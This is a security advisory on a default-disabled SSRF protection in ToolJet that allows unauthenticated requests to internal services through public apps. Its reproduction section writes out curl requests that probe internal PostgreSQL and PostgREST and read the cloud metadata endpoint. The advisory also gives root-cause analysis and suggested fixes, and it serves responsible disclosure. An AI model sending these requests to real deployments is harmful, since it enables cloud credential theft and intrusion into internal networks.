# GHSA-vx6g-wggx-mwwv

*Canonical version: <https://sfwani.github.io/advisories/ghsa-vx6g-wggx-mwwv/>*

**Server-Side Request Forgery (SSRF) Protection Disabled by Default Enables Unauthenticated SSRF via Public Apps**

| | |
|:--|:--|
| Advisory | [GHSA-vx6g-wggx-mwwv](https://github.com/ToolJet/ToolJet/security/advisories/GHSA-vx6g-wggx-mwwv) |
| CVE | not assigned |
| Severity | Medium (6.5) |
| CVSS vector | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N` |
| CWE | CWE-918 (Server-Side Request Forgery) |
| Published | 2026-12-01 |

### Affected versions

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `tooljet` | npm | <= 3.21.35 | n/a |

## Details

## Summary

ToolJet's SSRF protection is opt-in and disabled by default. The `SSRF_PROTECTION_ENABLED` environment variable must be explicitly set to `"true"` to activate any protection. When disabled (the default), the REST API plugin makes HTTP requests to any URL without restriction, including internal Docker services (PostgreSQL on port 5432, Redis on port 6379, PostgREST on port 3001), cloud metadata endpoints (169.254.169.254), and localhost services.

Combined with the public app authentication bypass in `QueryAuthGuard`, this is exploitable without any authentication.

## Affected Components

- `plugins/packages/common/lib/ssrf-protection.ts` line 43 (protection disabled by default)
- `plugins/packages/restapi/lib/index.ts` lines 58-59 (validation is no-op when disabled)
- `server/src/modules/data-queries/guards/query-auth.guard.ts` lines 42-45 (auth bypass for public apps)

## Steps to Reproduce

1. Deploy ToolJet using docker-compose (default configuration, no SSRF_PROTECTION_ENABLED set)
2. Create a workspace and sign in
3. Add a REST API data source (no base URL needed)
4. Create a new app with a REST API query:
   - URL: `{{components.urlInput.value}}`
   - Method: GET
5. Make the app public
6. Note the data query UUID
7. From an unauthenticated session:

```bash
# Probe internal PostgreSQL service
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://postgres:5432"}}'

# Access AWS cloud metadata
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://169.254.169.254/latest/meta-data/"}}'

# Access internal PostgREST API
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://postgrest:3000/"}}'
```

## Standalone Verification Script

```javascript
// Demonstrates SSRF protection is disabled by default
// No running ToolJet instance needed

function getSSRFConfig() {
    const enabled = process.env.SSRF_PROTECTION_ENABLED === 'true';
    const dnsCheck = process.env.SSRF_DNS_RESOLUTION_CHECK === 'true';
    const blockedSchemes = process.env.SSRF_BLOCKED_SCHEMES
        ? process.env.SSRF_BLOCKED_SCHEMES.split(',').map(s => s.trim())
        : [];
    return { enabled, dnsCheck, blockedSchemes };
}

const config = getSSRFConfig();
console.log('SSRF Protection Enabled:', config.enabled);  // false
console.log('DNS Check:', config.dnsCheck);                // false
console.log('Blocked Schemes:', config.blockedSchemes);    // []
console.log('VERDICT: All SSRF protections disabled by default');
```

## Root Cause

1. `ssrf-protection.ts` line 43: `const enabled = process.env.SSRF_PROTECTION_ENABLED === 'true'` defaults to false (opt-in, not opt-out)
2. `SSRF_PROTECTION_ENABLED` is not set in `.env.example`, docker-compose configs, or any deployment template
3. Even when enabled, `SSRF_BLOCKED_SCHEMES` defaults to empty (dangerous schemes like `file://` allowed)
4. Docker compose puts all services (server, postgres, redis, postgrest) on the same network with no isolation
5. The `got` HTTP library (v11) has no built-in private IP filtering

## Impact

- **Cloud deployments**: Access to cloud metadata service (169.254.169.254) enables credential theft for AWS IAM roles, GCP service accounts, Azure managed identities
- **Docker deployments**: Access to internal services (PostgreSQL for direct DB queries, Redis for cache manipulation and credential extraction, PostgREST for bypassing ToolJet authorization)
- **Any deployment**: Port scanning of internal networks, access to internal HTTP services, data exfiltration from internal APIs

## Suggested Fix

1. Change SSRF protection to opt-out (enabled by default): `const enabled = process.env.SSRF_PROTECTION_ENABLED !== 'false'`
2. Block dangerous URL schemes by default: `file://`, `gopher://`, `dict://`, `ftp://`
3. Enable DNS resolution check by default to prevent DNS rebinding
4. Add network isolation in docker-compose between the server and database/cache services
5. Document SSRF protection configuration prominently in deployment guides
